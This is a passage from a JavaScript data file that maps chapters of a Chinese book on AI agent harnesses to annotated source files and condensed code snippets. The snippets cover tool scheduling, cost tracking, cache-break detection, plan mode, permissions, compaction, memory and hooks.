      if (message.type === 'assistant')    yield* normalizeMessage(message)
      if (message.type === 'stream_event') updateUsage(currentUsage, ...)
    }
    yield { type: 'result', total_cost_usd: getTotalCost(), usage: this.totalUsage }
  }
}`
            }
        ]
    },
    "streaming-executor": {
        note: "流到即执行：工具一边流式到达一边按并发安全分组，安全的并行、不安全的串行。",
        files: [
            {
                path: "src/services/tools/toolOrchestration.ts",
                role: "并发调度核心：runTools 按 partitionToolCalls 的分组结果，对只读批并行(runToolsConcurrently)、副作用批串行(runToolsSerially)，并发上限默认 10。",
                symbols: ["runTools()", "partitionToolCalls()", "runToolsConcurrently()", "runToolsSerially()"],
                loc: "src/services/tools/toolOrchestration.ts · runTools / partitionToolCalls（真实源码节选）",
                snippet: `// 来源: src/services/tools/toolOrchestration.ts —— 流式并发调度（精简）
export async function* runTools(toolUseMessages, assistantMessages, canUseTool, ctx) {
  for (const { isConcurrencySafe, blocks } of partitionToolCalls(toolUseMessages, ctx)) {
    if (isConcurrencySafe)
      yield* runToolsConcurrently(blocks, assistantMessages, canUseTool, ctx) // 只读批并行
    else
      yield* runToolsSerially(blocks, assistantMessages, canUseTool, ctx)     // 副作用批串行
  }
}
// 相邻并发安全工具合并入同一批，否则各自单独成批
function partitionToolCalls(toolUseMessages, ctx) {
  return toolUseMessages.reduce((acc, toolUse) => {
    const tool = findToolByName(ctx.options.tools, toolUse.name)
    const parsed = tool?.inputSchema.safeParse(toolUse.input)
    const safe = parsed?.success ? Boolean(tool.isConcurrencySafe(parsed.data)) : false
    if (safe && acc[acc.length - 1]?.isConcurrencySafe) acc[acc.length - 1].blocks.push(toolUse)
    else acc.push({ isConcurrencySafe: safe, blocks: [toolUse] })
    return acc
  }, [])
}`
            }
        ]
    },
    "startup-optimization": {
        note: "并行预取 + 延迟加载 + 惰性求值，把启动从 160ms 压到 65ms；性能探针最先执行。",
        files: [
            {
                path: "src/utils/headlessProfiler.ts",
                role: "性能探针：headlessProfilerCheckpoint 在启动各阶段打时间戳，为优化提供度量基线。",
                symbols: ["headlessProfilerCheckpoint()"]
            },
            {
                path: "src/entrypoints/cli.tsx",
                role: "启动主链路：Bun 运行时 + Commander 解析 + 并行预取 I/O（与 import 链赛跑）+ 后续 await 预取结果，等待趋近 0。",
                symbols: ["main()"],
                loc: "src/entrypoints/cli.tsx · 启动路径（忠实机制）",
                snippet: `// 来源: src/entrypoints/cli.tsx 启动路径 —— 并行预取与延迟加载（精简）
headlessProfilerCheckpoint('startup_begin')          // 探针最先执行
const mdm = startMdmRawRead()                        // 并行预取：与 import 链赛跑
const keychain = startKeychainPrefetch()
// 延迟加载：重量级依赖首次用时才 require
const messageSelector = () => require('src/components/MessageSelector.js')
// 后续阶段 await 预取结果，此时子进程大概率已完成
const mdmConfig = await mdm
const creds = await keychain
// 串行 65+30+32+33=160ms -> 并行 max(...)=65ms`
            }
        ]
    },
    "cost-tracking": {
        note: "成本引擎按 输入/输出/缓存读/缓存写 分别计价，实时累计会话成本。",
        files: [
            {
                path: "src/utils/modelCost.ts",
                role: "计价核心：COST_TIER_* 价目表 + tokensToUSDCost 把四类 token 分别折算求和，calculateUSDCost/getModelCosts 按模型选档。",
                symbols: ["COST_TIER_3_15", "tokensToUSDCost()", "calculateUSDCost()", "getModelCosts()"],
                loc: "src/utils/modelCost.ts · 计价（真实源码节选）",
                snippet: `// 来源: src/utils/modelCost.ts —— 四类 token 分别计价（真实源码）
export const COST_TIER_3_15 = {
  inputTokens: 3, outputTokens: 15,           // 输出约输入 5 倍
  promptCacheWriteTokens: 3.75,               // 缓存写 +25%
  promptCacheReadTokens: 0.3,                 // 缓存读 -90%
  webSearchRequests: 0.01,
} as const satisfies ModelCosts
function tokensToUSDCost(c: ModelCosts, usage: Usage): number {
  return (usage.input_tokens / 1e6) * c.inputTokens
       + (usage.output_tokens / 1e6) * c.outputTokens
       + ((usage.cache_read_input_tokens ?? 0) / 1e6) * c.promptCacheReadTokens
       + ((usage.cache_creation_input_tokens ?? 0) / 1e6) * c.promptCacheWriteTokens
}`
            },
            {
                path: "src/cost-tracker.ts",
                role: "会话级累计：addToTotalSessionCost / addToTotalModelUsage 把单次成本累加进会话总量，formatTotalCost 展示，restore/save 持久化。",
                symbols: ["addToTotalSessionCost()", "addToTotalModelUsage()", "formatTotalCost()"]
            }
        ]
    },
    "cache-strategy": {
        note: "提示缓存命中靠三维度：系统提示稳定、子 Agent 继承、消息历史不可变；监控缓存断裂。",
        files: [
            {
                path: "src/services/api/promptCacheBreakDetection.ts",
                role: "缓存断裂检测：记录每次请求的提示快照(recordPromptState)，对响应做命中比对(checkResponseForCacheBreak)，stripCacheControl 归一后 diff 出导致断裂的字段。",
                symbols: ["recordPromptState()", "checkResponseForCacheBreak()", "stripCacheControl()", "computePerToolHashes()"],
                loc: "src/services/api/promptCacheBreakDetection.ts · 缓存断裂检测（忠实机制）",
                snippet: `// 来源: src/services/api/promptCacheBreakDetection.ts —— 缓存断裂检测（精简）
// 缓存键字节级匹配：系统提示 + 工具集 + 模型 + 消息前缀 + thinking 配置
function recordPromptState(snapshot) { /* 存本轮可缓存前缀的哈希快照 */ }
function stripCacheControl(blocks) { /* 去掉 cache_control 标记后再比对 */ }
// 命中率掉了就 diff 上一轮快照，定位是谁动了前缀（时间戳/工具顺序/历史改写）
async function checkResponseForCacheBreak(usage, model) {
  // cache_read 远低于预期 -> 触发 writeCacheBreakDiff 落盘诊断
}
// 维度一 系统提示稳定（禁注时间戳、工具排序）；维度二 fork 继承父前缀；维度三 历史 append-only`
            },
            {
                path: "src/query/deps.ts",
                role: "子 Agent 继承的依赖底座：callModel(queryModelWithStreaming) 注入点，fork 时拼接父消息前缀以命中父请求缓存。",
                symbols: ["QueryDeps", "productionDeps()", "callModel"]
            }
        ]
    },
    "plan-mode": {
        note: "Plan 模式：只读探索（规划）与可写执行（实施）分离，先想后做，子 Agent 禁入。",
        files: [
            {
                path: "src/tools/EnterPlanModeTool/EnterPlanModeTool.ts",
                role: "进入 Plan 模式：切换为只读权限上下文，禁止 agent 上下文进入，运行 prepareContextForPlanMode 副作用，返回探索→设计→呈现的行为指令。",
                symbols: ["EnterPlanModeTool", "handlePlanModeTransition()", "prepareContextForPlanMode()"],
                loc: "src/tools/EnterPlanModeTool/EnterPlanModeTool.ts · call（真实源码节选）",
                snippet: `// 来源: src/tools/EnterPlanModeTool/EnterPlanModeTool.ts —— 进入 Plan 模式（真实源码精简）
export const EnterPlanModeTool = buildTool({
  name: ENTER_PLAN_MODE_TOOL_NAME,
  isReadOnly() { return true },              // 工具本身只读
  isConcurrencySafe() { return true },
  async call(_input, context) {
    if (context.agentId)                     // 子 Agent 禁止进入 Plan 模式
      throw new Error('EnterPlanMode tool cannot be used in agent contexts')
    const appState = context.getAppState()
    handlePlanModeTransition(appState.toolPermissionContext.mode, 'plan')
    context.setAppState(prev => ({ ...prev,
      toolPermissionContext: applyPermissionUpdate(
        prepareContextForPlanMode(prev.toolPermissionContext),  // classifier 激活副作用
        { type: 'setMode', mode: 'plan', destination: 'session' }),
    }))
    return { data: { message: 'Entered plan mode...' } }   // 返回 6 步指令
  },
})`
            },
            {
                path: "src/tools/ExitPlanModeTool/ExitPlanModeV2Tool.ts",
                role: "退出 Plan 模式：恢复原模式（含 auto 闸门断路器回退 default），呈现计划走审批流程。",
                symbols: ["ExitPlanModeV2Tool"]
            }
        ]
    },
    "workflow-schedule": {
        note: "工作流串联多步骤；调度系统 cron 定时触发，含锁/抖动/错过检测三大防护。",
        files: [
            {
                path: "src/tasks.ts",
                role: "任务装配：getAllTasks 按特性开关组装可用任务（WorkflowTool 受 WORKFLOW_SCRIPTS 门控、MonitorMcp 受 MONITOR_TOOL 门控），getTaskByType 按类型取用。",
                symbols: ["getAllTasks()", "getTaskByType()"],
                loc: "src/tasks.ts · getAllTasks（真实源码节选）",
                snippet: `// 来源: src/tasks.ts —— 按特性开关装配任务（真实源码）
const LocalWorkflowTask = feature('WORKFLOW_SCRIPTS')
  ? require('./tasks/LocalWorkflowTask/LocalWorkflowTask.js').LocalWorkflowTask : null
const MonitorMcpTask = feature('MONITOR_TOOL')
  ? require('./tasks/MonitorMcpTask/MonitorMcpTask.js').MonitorMcpTask : null
export function getAllTasks(): Task[] {
  const tasks = [LocalShellTask, LocalAgentTask, RemoteAgentTask, DreamTask]
  if (LocalWorkflowTask) tasks.push(LocalWorkflowTask)   // 工作流：门控装配
  if (MonitorMcpTask)    tasks.push(MonitorMcpTask)      // 监控任务：门控装配
  return tasks
}`
            },
            {
                path: "src/Task.ts",
                role: "任务类型契约：TaskType 枚举（local_bash/local_agent/remote_agent/local_workflow/monitor_mcp/dream）与 Task 接口。",
                symbols: ["Task", "TaskType"]
            },
            {
                path: "src/utils/cronScheduler.ts",
                role: "本地 cron 调度器：createCronScheduler 提供文件锁防重复触发、抖动防惊群、错过检测补报，isRecurringTaskAged 处理重复任务过期。",
                symbols: ["createCronScheduler()", "isRecurringTaskAged()", "buildMissedTaskNotification()"]
            }
        ]
    }
};

// ==================== 模块十 · 实战工作台（workbench）====================
// 代码示例出自《claude-code-book》第 15 章；files 指向真实源码中的「参照实现」。
window.SOURCE_MAP.workbench = {
    "build-step1-loop": {
        note: "书 15.2 Step1 的 agentLoop ↔ 真实源码的 query 主循环：AsyncGenerator + while + 状态整体替换。",
        files: [
            {
                path: "src/query.ts",
                role: "书第15章 Step1「agentLoop.ts」的真实参照实现：query/queryLoop 是生产级的 AsyncGenerator 对话主循环，流式调模型→抽 tool_use→执行→回灌→不可变状态进入下一轮，「无工具调用即终止」。",
                symbols: ["query()", "queryLoop()", "while(true)", "yield"],
                loc: "src/query.ts · query / queryLoop（书 Step1 的真实参照）",
                snippet: `// 书 15.2 Step1 的 agentLoop 对应真实源码 src/query.ts 的 query 主循环（精简）
export async function* query(params) {
  let state = { messages: params.messages, turnCount: 1 }
  while (true) {
    yield { type: 'stream_request_start' }
    const toolUseBlocks = []
    for await (const m of deps.callModel({ messages: state.messages, ... })) {
      if (hasToolUse(m)) toolUseBlocks.push(...)        // 流到即收集
      yield m
    }
    if (toolUseBlocks.length === 0) return { reason: 'completed' }  // 无工具 -> 终止
    for await (const u of runTools(toolUseBlocks, canUseTool, ctx)) yield u  // 执行+回灌
    state = { ...state, messages: [...], turnCount: nextTurnCount }          // 整体替换
    continue
  }
}`
            }
        ]
    },
    "build-step2-tools": {
        note: "书 15.2 Step2 的 buildTool 工厂 + fail-closed 默认值 ↔ 真实源码 src/Tool.ts。",
        files: [
            {
                path: "src/Tool.ts",
                role: "书第15章 Step2「toolSystem.ts / buildTool」的真实参照：Tool 接口定义 name/description/inputSchema(Zod)/call 与 isReadOnly/isConcurrencySafe/isDestructive 安全标记，buildTool 用默认值打底（fail-closed），findToolByName 按名查找。",
                symbols: ["Tool<Input,Output>", "buildTool()", "findToolByName()", "isConcurrencySafe()", "isReadOnly()", "checkPermissions()"],
                loc: "src/Tool.ts · Tool 接口 / buildTool（书 Step2 的真实参照）",
                snippet: `// 书 15.2 Step2 的 Tool 协议 + buildTool 工厂对应真实源码 src/Tool.ts（精简）
// Tool 接口（节选）：安全标记 + Zod 输入校验
//   inputSchema: ZodType
//   isConcurrencySafe(input): boolean    // 可并发？
//   isReadOnly(input): boolean           // 只读？
//   isDestructive?(input): boolean       // 破坏性？
//   checkPermissions(...)                // 工具自身权限
export function buildTool<D extends AnyToolDef>(def: D): BuiltTool<D> {
  // 默认值打底（fail-closed：未声明则假设最危险），def 覆盖特有部分
  return { ...TOOL_DEFAULTS, ...def }
}
export function findToolByName(tools, name): Tool | undefined { /* 按名查找 */ }`
            }
        ]
    },
    "build-step3-permission": {
        note: "书 15.2 Step3 的 checkToolPermission 四阶段短路 ↔ 真实源码 src/utils/permissions/permissions.ts。",
        files: [
            {
                path: "src/utils/permissions/permissions.ts",
                role: "书第15章 Step3「permissions.ts / checkToolPermission」的真实参照：hasPermissionsToUseTool 是生产级权限闸门，checkRuleBasedPermissions 做 allow/deny/ask 规则匹配，任一阶段拒绝即短路。",
                symbols: ["hasPermissionsToUseTool", "hasPermissionsToUseToolInner()", "checkRuleBasedPermissions()", "getDenyRuleForTool()", "getAskRuleForTool()"],
                loc: "src/utils/permissions/permissions.ts · 权限管线（书 Step3 的真实参照）",
                snippet: `// 书 15.2 Step3 的 checkToolPermission 四阶段短路对应真实源码（机制精简）
// 阶段1 validateInput：工具自身输入校验，失败即短路拒绝
// 阶段2 tool.checkPermissions：工具自身权限，拒绝即短路
// 阶段3 规则匹配：getDenyRuleForTool / getAskRuleForTool / allow 规则
//        deny 命中 -> 拒绝；allow 命中 -> 通过；ask/unknown -> 进入阶段4
// 阶段4 交互确认：弹窗让用户决定；非交互且无规则命中 -> Fail Fast 拒绝
async function hasPermissionsToUseToolInner(tool, input, context) {
  const ruled = await checkRuleBasedPermissions(tool, input, context)
  if (ruled.behavior !== 'ask') return ruled        // allow/deny 直接返回
  return promptForUserConfirmation(tool, input)     // ask -> 交互确认
}`
            }
        ]
    },
    "build-step4-context": {
        note: "书 15.2 Step4 的多级 CompressionStrategy ↔ 真实源码的 autoCompact + microCompact。",
        files: [
            {
                path: "src/services/compact/autoCompact.ts",
                role: "书第15章 Step4「contextManager.ts / CompressionStrategy」的真实参照：autoCompactIfNeeded 按 token 占用判定是否触发全量摘要压缩（对应书中 summary 策略，>90% 触发）。",
                symbols: ["autoCompactIfNeeded()"],
                loc: "src/services/compact/autoCompact.ts · autoCompactIfNeeded（书 Step4 的真实参照）",
                snippet: `// 书 15.2 Step4 的 ContextManager 多级压缩对应真实源码的 compact 服务（机制精简）
// summary 策略（重）：autoCompactIfNeeded —— token 占用越过阈值 -> 生成对话摘要
async function autoCompactIfNeeded(messages, ctx) {
  if (!shouldAutoCompact(messages)) return messages   // 未越阈值，原样返回
  const summary = await summarizeConversation(messages)
  return [systemPrompt, { role: 'user', content: summary }]
}
// snip 策略（轻）由 microCompact 承担：只保留系统消息 + 最近若干条`
            },
            {
                path: "src/services/compact/microCompact.ts",
                role: "书中 snip（裁剪）策略的真实参照：microcompactMessages 做廉价的历史裁剪，低阈值先触发。",
                symbols: ["microcompactMessages()"]
            }
        ]
    },
    "build-step5-memory": {
        note: "书 15.2 Step5 的 MemoryStore（提取/存储/相关性注入）↔ 真实源码 src/memdir。",
        files: [
            {
                path: "src/memdir/findRelevantMemories.ts",
                role: "书第15章 Step5「memory.ts / getRelevantMemories」的真实参照：findRelevantMemories 扫描记忆头、用 Sonnet 按相关性选出最多 5 条注入，alreadySurfaced 过滤已展示项，避免全量注入稀释关键信息。",
                symbols: ["findRelevantMemories()", "selectRelevantMemories()", "RelevantMemory"],
                loc: "src/memdir/findRelevantMemories.ts · findRelevantMemories（书 Step5 的真实参照）",
                snippet: `// 书 15.2 Step5 的 getRelevantMemories 对应真实源码（精简）
export async function findRelevantMemories(query, memoryDir, signal, recentTools = [], alreadySurfaced = new Set()) {
  const memories = (await scanMemoryFiles(memoryDir, signal))
    .filter(m => !alreadySurfaced.has(m.filePath))   // 过滤已展示，省下 5 槽预算
  if (memories.length === 0) return []
  const selectedFilenames = await selectRelevantMemories(query, memories, signal, recentTools) // Sonnet 选相关
  // 选择性注入：最多 5 条，只取确有帮助的，正在用的工具的参考文档不选（去噪）
  return selected.map(m => ({ path: m.filePath, mtimeMs: m.mtimeMs }))
}`
            },
            {
                path: "src/memdir/memoryScan.ts",
                role: "书中「提取什么/存多久」的真实参照：scanMemoryFiles 扫描记忆目录读取 frontmatter 头、按 mtime 最新优先排序并截断到 200，formatMemoryManifest 生成清单。",
                symbols: ["scanMemoryFiles()", "formatMemoryManifest()", "MemoryHeader"]
            }
        ]
    },
    "build-step6-hooks": {
        note: "书 15.2 Step6 的 HookRunner（事件过滤 + spawn 进程 + 阻塞短路）↔ 真实源码 src/utils/hooks.ts。",
        files: [
            {
                path: "src/utils/hooks.ts",
                role: "书第15章 Step6「hooks.ts / HookRunner」的真实参照：getMatchingHooks 按 event+matcher 过滤，execCommandHook 独立进程执行（超时保护），executeHooks 编排并对阻塞结果短路；钩子是建议者非命令者。",
                symbols: ["executeHooks()", "getMatchingHooks()", "execCommandHook()", "matchesPattern()", "hasBlockingResult()", "executePreToolHooks()"],
                loc: "src/utils/hooks.ts · 钩子执行（书 Step6 的真实参照）",
                snippet: `// 书 15.2 Step6 的 HookRunner 对应真实源码 src/utils/hooks.ts（机制精简）
// 1) 过滤：getMatchingHooks 按 event + matcher 匹配（matchesPattern 支持通配）
async function getMatchingHooks(event, toolName, ...) { /* 返回 MatchedHook[] */ }
// 2) 执行：execCommandHook 用子进程跑命令，带超时；HookResult 含 outcome/decision
async function execCommandHook(hook, input, ...) {
  // spawn 命令，HOOK_INPUT 经 env/stdin 传入，超时即视为 error
}
// 3) 编排+短路：executeHooks 逐个跑，hasBlockingResult 命中阻塞即短路
function hasBlockingResult(results): boolean { /* 任一 blocking 即 true */ }
// 专用入口：executePreToolHooks / executePostToolHooks / executeStopHooks ...`
            }
        ]
    },
    "build-assemble": {
        note: "书 15.2 把六步组件按数据流接线 ↔ 真实源码里 query 主循环 + QueryEngine 已是完整组装。",
        files: [
            {
                path: "src/query.ts",
                role: "书第15章「最小可运行 Harness」组装的真实参照：query 主循环已把工具执行(runTools)、权限(canUseTool)、钩子在工具前后插入、压缩挂在循环上，端到端串起一次任务。",
                symbols: ["query()", "runTools()", "canUseTool"]
            },
            {
                path: "src/QueryEngine.ts",
                role: "更上层的组装参照：QueryEngine.submitMessage 接线系统提示构建、init 消息、query 循环与成本/用量收尾——书中 runHarness 的生产对应物。",
                symbols: ["QueryEngine", "submitMessage()"]
            }
        ]
    },
    "build-selection": {
        note: "书 15.1 决策树（是否多轮循环→是否副作用→是否需成本/安全）+ 运行时选型 ↔ 真实入口与任务装配。",
        files: [
            {
                path: "src/entrypoints/cli.tsx",
                role: "书第15章「何时上 Harness + 运行时选型」的真实参照：cli 入口体现 Bun 运行时选型与完整 Harness 启动链路（对应决策树「需要自主循环+副作用+成本安全」的最终落点）。",
                symbols: ["main()"]
            },
            {
                path: "src/tasks.ts",
                role: "运行时按需装配的真实参照：getAllTasks 用特性开关在「简单任务 vs 完整工作流」之间分档装配，呼应书中按任务复杂度选择架构。",
                symbols: ["getAllTasks()", "getTaskByType()"]
            }
        ]
    },
    "build-observability": {
        note: "书 15.3/15.4 可观测性四层（日志→指标→追踪→异常检测）↔ 真实源码 telemetry + analytics。",
        files: [
            {
                path: "src/utils/telemetryAttributes.ts",
                role: "书第15章「分布式追踪/聚合指标」层的真实参照：getTelemetryAttributes 构建 OpenTelemetry 指标维度（user/session/account/terminal），并按基数开关控制注入哪些标签。",
                symbols: ["getTelemetryAttributes()", "shouldIncludeAttribute()"],
                loc: "src/utils/telemetryAttributes.ts · getTelemetryAttributes（书可观测性的真实参照）",
                snippet: `// 书 15.3 第三层「分布式追踪/指标维度」对应真实源码（真实源码精简）
export function getTelemetryAttributes(): Attributes {
  const attributes: Attributes = { 'user.id': getOrCreateUserID() }
  // 基数开关：按 OTEL_METRICS_INCLUDE_* 决定是否注入高基数标签
  if (shouldIncludeAttribute('OTEL_METRICS_INCLUDE_SESSION_ID')) attributes['session.id'] = getSessionId()
  if (shouldIncludeAttribute('OTEL_METRICS_INCLUDE_VERSION'))    attributes['app.version'] = MACRO.VERSION
  // OAuth 账户 / terminal 类型等维度按需补充
  return attributes
}`
            },
            {
                path: "src/services/analytics/index.ts",
                role: "书第15章「结构化日志/行为指标」层的真实参照：logEvent 是结构化事件埋点入口，对应书中第一层结构化日志与第二层聚合指标的事件源。",
                symbols: ["logEvent()"]
            }
        ]
    }
};

if (typeof module !== 'undefined') module.exports = { SOURCE_MAP: window.SOURCE_MAP };
